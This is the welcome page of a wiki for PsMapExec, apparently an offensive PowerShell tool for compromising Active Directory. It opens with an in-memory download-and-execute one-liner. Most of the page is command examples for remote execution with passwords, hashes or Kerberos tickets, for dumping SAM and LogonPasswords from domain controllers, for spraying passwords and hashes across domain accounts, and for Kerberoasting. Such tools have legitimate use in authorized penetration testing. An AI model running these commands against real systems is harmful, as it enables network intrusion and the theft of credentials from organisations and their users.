# Welcome

Welcome to the PsMapExec Wiki. The purpose of the Wiki is to give insturction on how to fully utilize PsMapExec to dominate Active Directory. Please see the sidebar to the right. It is highly recommended to read through the pages in order.


🚧 This Wiki is currently under development


## TL;DR

### Load the script directly into memory
```powershell
IEX(New-Object System.Net.WebClient).DownloadString("https://raw.githubusercontent.com/The-Viper-One/PsMapExec/main/PsMapExec.ps1")
```
### Quick examples
```bash
# Execute WMI commands over all systems in the domain using password authentication
 PsMapExec -Targets all -Method WMI -Username Admin -Password Pass -Command whoami

# Execute WinRM commands over all systems in the domain using hash authentication
PsMapExec -Targets all -Method WinRM -Username Admin -Hash [Hash] -Command whoami

# Check RDP Access against workstations in the domain and using local authentication
PsMapExec -Targets Workstations -Method RDP -Username LocalAdmin -Password Pass -LocalAuth
 
# Dump SAM on a single system using SMB and a -ticket for authentication
PsMapExec -Targets DC01.Security.local -Method SMB -Ticket [Base64-Ticket] -Module SAM

# Check SMB Signing on all domain systems
PsMapExec -Targets All -Method GenRelayList

# Dump LogonPasswords on all Domain Controllers over WinRM
PsMapExec -Targets DCs -Method WinRM -Username Admin -Password Pass -Module LogonPasswords

# Use WMI to check current user admin access from systems read from a text file
PsMapExec -Targets C:\temp\Systems.txt -Method WMI

# Spray passwords across all accounts in the domain
PsMapExec -Method Spray -SprayPassword [Password]

# Spray Hashes across all accounts in the domain that have AdminCount=1
PsMapExec -Targets "AdminCount=1" -Method Spray -SprayHash [Hash]

# Spray Hashes across all Domain Admin group users
PsMapExec -Targets "Domain Admins" -Method Spray -SprayHash [Hash]

# Kerberoast 
PsMapExec -Method Kerberoast -ShowOutput

# IPMI
PsMapExec -Targets 192.168.1.0/24 -Method IPMI
```

### Targets Acquisition
Target acquisition through PsMapExec is utilized through ADSI Searcher. As long as you are operating from a domain joined system as a domain user account, no issues should be encountered when acquiring targets.
By default only enabled Active Directory computer accounts are populated into the target list. PsMapExec will set the Domain to the current user domain unless -Domain is specified.
IP address targeting is less preffered than using the built in ldap queries.
```powershell
# All workstations, servers and domain controllers within the domain
PsMapExec [Method] -Targets All

# All workstations, servers and domain controllers on the specified domain
PsMapExec [Method] -Targets All -Domain [Domain]

# Only servers from the domain (exluding DCs)
PsMapExec [Method] -Targets Servers

# Only Domain Controllers from the domain
PsMapExec [Method] -Targets DCs

# Only workstations from the domain
PsMapExec [Method] -Targets Workstations

# Set the target values to a defined computer name
PsMapExec [Method] -Targets DC01.Security.local

# Read targets from file
PsMapExec [Method] -Targets "C:\Targets.txt"

# Wildcard filtering
PsMapExec [Method] -Targets SRV*

# Single IP Address
PsMapExec [Method] -Targets 192.168.56.11

# CIDR Range
PsMapExec [Method] -Targets 192.168.56.0/24
```
### Authentication Types
When  -Command and -Module are omitted, PsMapExec will simply check the provided or current user credentials against the specified target systems for administrative access over the specified method.
```powershell
# Current user
PsMapExec [Method] -Targets All

# With Password
PsMapExec -Targets All -Username [Username] -Password [Password]

# With Hash
PsMapExec [Method] -Targets All -Username [Username] -Hash [RC4/AES256/NTLM]

# With Ticket
PsMapExec [Method] -Targets All -Ticket [doI.. OR Path to ticket file]

# Local Authentication (WMI only)
PsMapExec WMI -Targets All -LocalAuth -Username [Username] -Password [Password]
```
### Command Execution
All currently supported command execution methods support the -Command  parameter. The command parameter can be appended to the above Authentication Types to execute given commands as a specified or  the current user.
```powershell
PsMapExec [Method] -Targets All -Command [Command]
```

### Module Execution
All currently supported command execution methods support the -Module  parameter. The module parameter can be appended to the Authentication Types to execute given modules as a specified or the current user. 
```powershell
PsMapExec [Method] -Targets All -Module [Module]
```